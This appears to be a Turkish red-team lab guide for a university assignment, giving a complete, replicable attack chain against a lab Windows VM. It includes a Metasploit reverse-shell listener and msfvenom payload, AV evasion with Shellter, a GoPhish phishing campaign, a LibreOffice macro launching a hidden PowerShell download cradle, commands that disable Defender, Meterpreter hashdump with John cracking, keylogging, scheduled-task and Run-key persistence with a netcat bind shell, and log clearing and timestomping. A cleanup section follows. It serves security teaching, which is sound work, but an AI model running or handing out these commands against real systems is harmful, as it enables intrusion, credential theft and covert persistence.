# 02 — RED TEAM: Saldırının tam akışı (Faz 2)

**Rapor bölümü:** *Descrição do ataque (GoPhish + Metasploit)* — raporun kalbi.
Hocanın kritik cümlesi: **"detalhe que permita a sua replicação"** → komutları eksiksiz koy, her
adımda (a) ne yaptın, (b) tam komut, (c) ekran görüntüsü, (d) MITRE Tactic+ID, (e) Kill Chain aşaması.

> LHOST = **192.168.4.155** (saldırgan Kali). Kurban = **192.168.4.153**. IP'leri kendi makinene göre doğrula.
> Hazır artifact'lar: `artifacts/red/`. Kanıt: `evidence/red/`.

Akış: 5.1 Listener → 5.2 Payload → 5.3 GoPhish → 5.4 Initial Access → 5.5 AV Evasion →
5.6 Meterpreter → 5.7 Post-exploitation → 5.8 Persistence → 5.9 Rastro gizleme.

---

## 5.1 — Listener'ı kur (C2 dinleyici)   · Kill Chain: C2 · MITRE: T1071
Saldırgan Kali'de, Meterpreter oturumunu karşılayacak dinleyici. `AutoRunScript migrate` ile oturum
açılır açılmaz daha kalıcı bir sürece taşınır.
```bash
msfconsole -q -x "use multi/handler; \
set payload windows/x64/meterpreter/reverse_tcp; \
set lhost 192.168.4.155; \
set lport 9001; \
set AutoRunScript post/windows/manage/migrate; \
exploit"
```
Bu terminali **açık bırak**. Hazır dosya: `artifacts/red/msf-listener.rc` (`msfconsole -q -r msf-listener.rc`).
**Kanıt:** `evidence/red/51-listener.png`

---

## 5.2 — Payload üret (silahlandırma)   · Kill Chain: Weaponization · MITRE: T1105
```bash
cd ~/Desktop/meta
msfvenom -p windows/x64/meterpreter/reverse_tcp \
  LHOST=192.168.4.155 LPORT=9001 -f exe -o reverse.exe
python3 -m http.server 80      # ayrı terminal: kurbana servis
```
**AV atlatma (opsiyonel, "evasão" başlığını güçlendirir) — Shellter:** ham reverse.exe Defender'a
yakalanır. Shellter payload'ı meşru bir PE'ye (ör. putty.exe) enjekte eder → imza tabanlı tespit atlanır.
```bash
sudo apt install shellter
sudo dpkg --add-architecture i386 && sudo apt install wine32:i386 -y
cd /usr/share/windows-resources/shellter
sudo wine shellter.exe     # Auto mode → hedef PE: putty.exe → payload: meterpreter reverse_tcp
```
MITRE: T1027 (Obfuscation) / T1036 (Masquerading). Bkz. `TROUBLESHOOTING.md #K4`.
**Kanıt:** `evidence/red/52-msfvenom.png`

---

## 5.3 — GoPhish phishing kampanyası (teslim)   · Kill Chain: Delivery · MITRE: T1566.001
Panelde (`https://192.168.4.155:3333`) 5 parça: **Sending Profile → Landing Page → Email Template →
Users&Groups → Campaign**. Adım adım: `artifacts/red/gophish/campaign-setup.md`.
- **Sending Profile:** lab için `temp-mail.org`, veya Gmail App Password + `smtp.gmail.com:587`.
- **Landing Page:** `artifacts/red/gophish/landing-educational.html` (farkındalık temalı — etik tercih).
- **Email Template:** `artifacts/red/gophish/email-template.html` (ikna metni + zararlı ek).
- **Users&Groups:** hedef = kurban lab e-postan.
- **Campaign:** Launch → "Opened / Clicked / Submitted" istatistiği → **ekran görüntüsü rapora**.
**Kanıt:** `evidence/red/53-gophish-campaign.png`, `54-email-received-victim.png`

---

## 5.4 — Zararlı ek + Initial Access   · Delivery→Exploitation · T1566.001 + T1204.002 + T1059.001
> ⚠️ **Bu labda kurbanda MS Office YOK** → ek = **makrolu LibreOffice Calc (`.ods`)**.
> Tam yönerge + hazır makro (base64 payload dahil): **`artifacts/red/macro/libreoffice-macro.md`**.

Ek = `.ods`. Kurban **"Enable Macros"** der → LibreOffice Basic `OnOpen` makrosu, **`WScript.Shell`**
ile gizli PowerShell başlatır; PowerShell Kali'nin web sunucusundan (`:8000/sh.ps1`) reverse shell'i
indirip **bellekte çalıştırır** (download cradle, **T1105**). PowerShell'i doğuran süreç = **`soffice.bin`**.
> ⚠️ **ÖNEMLİ (test edilerek bulundu, #L8):** LibreOffice Basic `Shell()` bu Windows kurulumunda process
> başlatamadı; **`WScript.Shell.Run` şart**. Ayrıca uzun base64'ü makroya gömmek yerine cradle kullan.
İlk shell için Kali'de netcat dinleyici (port 4443): `nc -lvnp 4443`.
Kurban açınca → makro → gizli PowerShell saldırgana bağlanır → **Initial Access + Execution**.
(Office olsaydı: VBA `Workbook_Open`, parent `EXCEL.EXE` — referans: `artifacts/red/macro/ThisWorkbook.vba`.)
**Kanıt:** `evidence/red/55-victim-enable-macros.png`, `56-nc-shell.png`

---

## 5.5 — AV Evasion   · Defense Evasion · T1562.001 / T1027
İki katman:
1. **Obfuscation (T1027):** PowerShell'de string parçalama (`'19'+'2.168'...`), `iex` yerine
   ayrılmış yazım, Invoke-Obfuscation. Amaç imza tabanlı tespiti atlatmak.
2. **Defender'ı devre dışı (T1562.001):** bağlantı sonrası, Meterpreter'a geçmeden:
   ```powershell
   Set-MpPreference -DisableRealtimeMonitoring $true
   ```
> ⚠️ Bu komut çok "gürültülü" — Blue Team bunu Event ID **5001/5007** olarak kolayca yakalar.
> Raporda "saldırgan sessizlik ↔ kalıcılık arasında seçim yapar" tartışmasını ekle.
**Kanıt:** `evidence/red/57-defender-disabled.png`

---

## 5.6 — Meterpreter'a yükseltme   · Installation + C2 · T1105
Mevcut shell'den reverse.exe indir + çalıştır. **Not:** payload'lar **:8000**'de servis ediliyor
(port 80'i GoPhish phishing sunucusu kullanıyor). ⚠️ Defender + Tamper Protection AÇIK olduğu için
ham `reverse.exe` yakalanabilir (bkz. `TROUBLESHOOTING #L3`) → canlı testte görürüz; gerekirse
in-memory PowerShell Meterpreter / Shellter'a döneriz.
```powershell
Invoke-WebRequest -Uri "http://192.168.4.155:8000/reverse.exe" -OutFile $env:TEMP\reverse.exe
Start-Process $env:TEMP\reverse.exe
```
Kali'deki 5.1 dinleyicisinde `meterpreter >` açılır, AutoRunScript ile `notepad.exe`'ye taşınır:
```
[+] Successfully migrated into process 6512
[*] Meterpreter session 1 opened (192.168.4.155:9001 -> 192.168.4.153:50344)
meterpreter >
```
**Kanıt:** `evidence/red/58-meterpreter-session.png`

---

## 5.7 — Post-exploitation: credential dumping + cracking   · Actions on Objectives · T1003.002
```
meterpreter > sysinfo
meterpreter > getuid
meterpreter > getprivs
meterpreter > ps                 # explorer.exe PID'ini bul
meterpreter > migrate 4312       # explorer.exe'ye taşın (daha gizli)
meterpreter > hashdump           # SAM NTLM hash'leri (T1003.002)
```
hashdump çıktısını `hash.txt`'e kaydet, John ile kır:
```bash
sudo apt install wordlists
john --format=NT --wordlist=/usr/share/wordlists/rockyou.txt hash.txt --fork=2
john --show --format=NT hash.txt
```
Ek "actions on objectives" (1-2 göster): `screenshot`, `download C:\...\gizli.docx`,
`keyscan_start` / `keyscan_dump`, `shell`.
**Kanıt:** `evidence/red/59-hashdump.png`, `60-john-cracked.png`

---

## 5.8 — Persistence: Scheduled Task   · Installation · T1053.005 / T1547.001
Her oturum açılışında reverse shell çalıştıran görev. Script: `artifacts/red/persistence/scheduled-task.ps1`.
```powershell
$Action  = New-ScheduledTaskAction -Execute "powershell.exe" -Argument "-ExecutionPolicy Bypass -WindowStyle Hidden -Command IEX(New-Object Net.WebClient).DownloadString('http://192.168.4.155/abc.ps1')"
$Trigger = New-ScheduledTaskTrigger -AtLogOn
Register-ScheduledTask -TaskName "MyLoginTask" -Action $Action -Trigger $Trigger -User "$env:UserName" -RunLevel Highest
```
**Alternatifler (raporda "birden fazla yol" iyi durur):**
```powershell
# Registry Run key (T1547.001)
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v nc /t REG_SZ /d "c:\windows\nc.exe -Ldp 4444 -e cmd.exe" /f
# Netcat bind shell + firewall kuralı
Invoke-WebRequest -Uri "http://192.168.4.155/nc.exe" -OutFile nc.exe
New-NetFirewallRule -DisplayName "Allow nc" -Direction Inbound -Action Allow -Protocol TCP -LocalPort 4444 -Profile Any
```
**Kanıt:** `evidence/red/61-scheduled-task.png`

---

## 5.9 — Rastro gizleme   · Defense Evasion · T1070.006 / T1070.001
```
meterpreter > timestomp reverse.exe -z "01/01/2020 10:00:00"
meterpreter > clearev
```
+ indirilen `reverse.exe`, `nc.exe`, makro dosyasını sil.
> İroni (raporda vurgula): **her gizleme girişimi kendi izini bırakır** (clearev → Event 1102).
> Bu, Blue Team bölümünün altın kaynağı.
**Kanıt:** `evidence/red/62-timestomp-clearev.png`

---

# Cleanup — Makineyi eski haline getirme (Faz 5)
Hocanın açık isteği: *"os passos para reverter a máquina ao seu estado inicial"*. İki yol:

**Yol 1 — Snapshot (en temiz):** **`saldiri-oncesi`** snapshot'ına dön — 3 VM'de de var (LibreOffice
kurulu, `.ods` silahlı, saldırı öncesi hâl). (`temiz-lab-hazir` = LibreOffice sonrası; `temiz-baslangic`
= en saf hâl — sadece kurbanda.)
```powershell
$vmrun = "C:\Program Files (x86)\VMware\VMware Workstation\vmrun.exe"
& $vmrun -T ws revertToSnapshot "D:\Virtual Machines\Windows 10 x64 MCiber.vmx" "saldiri-oncesi"
& $vmrun -T ws revertToSnapshot "D:\Virtual Machines\Purple MCiber.vmx" "saldiri-oncesi"
& $vmrun -T ws revertToSnapshot "D:\Virtual Machines\Elastic purple.vmx" "saldiri-oncesi"
```

**Yol 2 — Manuel (raporda "snapshot yoksa" senaryosu):** `artifacts/red/cleanup/revert-manual.ps1`
```powershell
Unregister-ScheduledTask -TaskName "MyLoginTask" -Confirm:$false
reg delete "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" /v nc /f
Remove-NetFirewallRule -DisplayName "Allow nc"
Remove-Item reverse.exe, nc.exe, abc.ps1 -Force -ErrorAction SilentlyContinue
Set-MpPreference -DisableRealtimeMonitoring $false
# Saldırgan tarafı:  meterpreter > exit
```
**Kanıt:** `evidence/red/63-cleanup.png`
